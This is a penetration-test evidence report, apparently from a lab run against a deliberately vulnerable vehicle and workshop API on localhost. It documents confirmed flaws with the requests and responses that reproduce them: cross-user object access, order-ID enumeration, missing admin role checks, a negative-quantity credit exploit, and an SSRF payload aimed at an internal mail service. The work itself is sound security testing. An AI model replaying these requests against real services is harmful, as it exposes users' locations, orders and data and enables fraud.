# Phase 2 evidence (reproducible)

Generated 2026-12-03T20:20:58Z against http://127.0.0.1:8888. Tokens and passwords redacted. VULN = confirmed; OK = not vulnerable; NOTE = misconfiguration observed.

### F1 — A reads B's vehicle location by UUID (UUID leaked via community feed)
`GET /identity/api/v2/vehicle/<B-uuid>/location` -> **200** **VULN**

```
{"carId":"8a9633bd-8a71-45fe-a3a6-daf53e4de841","vehicleLocation":{"id":3,"latitude":"37.746880","longitude":"-84.301460"},"fullName":"FinShield User B","email":"userb@finshield.test"}
```

### F2 — A reads B's order #8; then walks order IDs 1-5 -> [200, 200, 200, 200, 200]
`GET /workshop/api/shop/orders/8` -> **200** **VULN**

```
{"order":{"id":8,"user":{"email":"userb@finshield.test","number":"9000000011"},"product":{"id":1,"name":"Seat","price":"10.00","image_url":"images/seat.svg"},"quantity":1,"status":"delivered","transaction_id":"78b9896f-70f3-41ab-9967-057a7de25c8a","created_on":"2026-12-03T20:20:56.553581"},"payment":{"transaction_id":"78b9896f-70f3-41ab-9967-057a7de25c8a","order_id":8,"amount":10,"paid_on":"2026-12-03T20:20:56.553581","card_number":"XXXXXXXXXXXX7588","card_owner_name":"FinShield User B","card_type":"Visa","card_expiry":"03/2030","currency":"USD"}}
```

### F3 — Normal user lists all users' email + credit
`GET /workshop/api/management/users/all` -> **200** **VULN**

```
{"users":[{"user":{"email":"adam007@example.com","number":"9876895423"},"available_credit":100.0},{"user":{"email":"pogba006@example.com","number":"9876570006"},"available_credit":100.0},{"user":{"email":"robot001@example.com","number":"9876570001"},"available_credit":100.0},{"user":{"email":"test@example.com","number":"9876540001"},"available_credit":100.0},{"user":{"email":"admin@example.com","number":"9010203040"},"available_credit":100.0},{"user":{"email":"jhon@example.com","number":""},"available_credit":0.0},{"user":{"email":"james@example.com","number":""},"available_credit":0.0},{"user":{"email":"usera@finshield.test","number":"9000000000"},"available_credit":600.0},{"user":{"email": ...[truncated]
```

### F4 — Normal user calls admin delete (video id 2); 200/404 = handler ran, no role gate
`DELETE /identity/api/v2/admin/videos/2` -> **404** **VULN**

```
{"message":"Sorry, Didn't get any profile video name for the user.","status":404}
```

### F5 — Order quantity -50 of a $10 item; credit 600.0 -> 1100.0
`POST /workshop/api/shop/orders` -> **200** **VULN**
Request body: `{"product_id": 1, "quantity": -50}`

```
{"id":9,"message":"Order sent successfully.","credit":1100.0}
```

### F6 — Vehicle object returns fields ['id', 'model', 'owner', 'pincode', 'previousOwners', 'status', 'uuid', 'vehicleLocation', 'vin', 'year']; pincode present=True
`GET /identity/api/v2/vehicle/vehicles` -> **200** **VULN**

```
{"id": 52, "uuid": "5b90d902-f90d-43e1-be48-5b308e3a7263", "pincode": "7646", "vin": "39029A2UGR9WUV4DB", "year": 2026, "status": "INACTIVE", "previousOwners": [], "model": {"id": 2, "model": "Aventador", "fuel_type": "PETROL", "vehicle_img": "images/lamborghini-aventador.jpg", "vehiclecompany": {"id": 2, "name": "Lamborghini"}}, "vehicleLocation": {"id": 2, "latitude": "31.284788", "longitude": "-92.471176"}}
```

### F7 — Server fetches attacker-controlled mechanic_api (internal-only service)
`POST /workshop/api/merchant/contact_mechanic` -> **200** **VULN**
Request body: `{"mechanic_code": "TRAC_JHN", "problem_details": "finshield ssrf probe", "vin": "ABCDEF1234567890X", "mechanic_api": "http://mailhog:8025/api/v2/messages", "number_of_repeats": 1, "repeat_request_if_failed": false}`

```
{"response_from_mechanic_api":{"total":4,"count":4,"start":0,"items":[{"ID":"-DPkGJZzUSkTwKtvh1fj8tmXMIZEYjLrYIFVSpqQB6s=@mailhog.example","From":{"Relays":[],"Mailbox":"no-reply","Domain":"example.com","Params":""},"To":[{"Relays":[],"Mailbox":"usera","Domain":"finshield.test","Params":""}],"Content":{"Headers":{"Content-Transfer-Encoding":["7bit"],"Content-Type":["text/html; charset=us-ascii"],"Date":["Thu, 3 Dec 2026 20:18:33 +0000 (UTC)"],"From":["no-reply@example.com"],"MIME-Version":["1.0"],"Message-ID":["<855758472.3.1796329113779@c0dcef6a15c3>"],"Received":["from c0dcef6a15c3 by mailhog.example (MailHog)\r\n          id -DPkGJZzUSkTwKtvh1fj8tmXMIZEYjLrYIFVSpqQB6s=@mailhog.example; Th ...[truncated]
```

### F8 — JWT lifetime 168h; unauthenticated status codes vary: {'/identity/api/v2/user/dashboard': 404, '/workshop/api/shop/products': 401, '/community/api/v2/community/posts/recent': 401}
`GET (various, no token)` -> **-** **NOTE**

```
{"/identity/api/v2/user/dashboard": 404, "/workshop/api/shop/products": 401, "/community/api/v2/community/posts/recent": 401}
```

### C4a — Signup with role+credit injected; result role=ROLE_USER credit=100.0
`POST /identity/api/auth/signup` -> **200** OK (fields ignored)

```
{"role": "ROLE_USER", "available_credit": 100.0}
```
